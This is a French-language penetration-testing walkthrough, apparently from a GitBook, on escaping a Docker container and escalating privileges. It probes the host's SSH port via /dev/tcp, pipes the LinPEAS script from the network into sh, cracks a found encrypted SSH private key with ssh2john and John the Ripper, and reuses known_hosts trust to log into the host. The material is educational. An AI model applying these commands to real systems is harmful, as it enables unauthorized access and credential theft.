---
icon: docker
---

# Évasion Docker (clés SSH) - Élévation de privilèges Linux

Nous observons que nous sommes dans un conteneur et utilisons la commande pour trouver l'adresse du conteneur réel (192.168.150.1). Ensuite, nous vérifions si le port 22 est ouvert sur cette machine.

<figure><img src="../../.gitbook/assets/image (1991).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1997).png" alt=""><figcaption></figcaption></figure>

```bash
echo '' > /dev/tcp/192.168.150.1/22
```

<figure><img src="../../.gitbook/assets/image (1998).png" alt=""><figcaption></figcaption></figure>

### **Énumération du Système (**[**LINpeas**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

Nous utilisons Linpeas pour la reconnaissance des privilèges:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../.gitbook/assets/image (1992).png" alt=""><figcaption></figcaption></figure>

#### Nous repérons un dossier tgz inattendu dans le répertoire racine.

<figure><img src="../../.gitbook/assets/image (1993).png" alt=""><figcaption></figcaption></figure>

```bash
cp /.oldkeys.tgz /tmp/
cd !$
mv .oldkeys.tgz oldkeys.tgz
tar -xf oldkeys.tgz
```

### **Crack de la Clé SSH Privée Protégée:**

#### Identification de la clé SSH privée

Nous identifions une paire de clés SSH publique et privée OpenSSH.

<figure><img src="../../.gitbook/assets/image (1994).png" alt=""><figcaption></figcaption></figure>

#### Crackage de la clé privée:

* Nous observons que la clé privée est chiffrée

<figure><img src="../../.gitbook/assets/image (1995).png" alt=""><figcaption></figcaption></figure>

* Nous utilisons **ssh2john.py** pour convertir le contenu du fichier en un hash:

```bash
python2.7 /usr/share/john/ssh2john.py id_rsa
```

<figure><img src="../../.gitbook/assets/image (1996).png" alt=""><figcaption></figcaption></figure>

* Ensuite, nous utilisons John the Ripper pour casser le hash avec un fichier de mots de passe.

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../.gitbook/assets/image (1999).png" alt=""><figcaption></figcaption></figure>

#### Accès en tant que root:

Nous obtenons l'accès à la machine en tant que root.

<figure><img src="../../.gitbook/assets/image (2000).png" alt=""><figcaption></figcaption></figure>

### **Abus de la Confiance des Paires de Clés SSH pour Échapper du Conteneur:**

Nous tentons de migrer vers une autre machine en utilisant la configuration de known\_hosts dans le répertoire ssh du conteneur, ce qui nous permet de nous connecter à l'utilisateur admin sur la machine hôte.

<figure><img src="../../.gitbook/assets/image (2001).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2002).png" alt=""><figcaption></figcaption></figure>
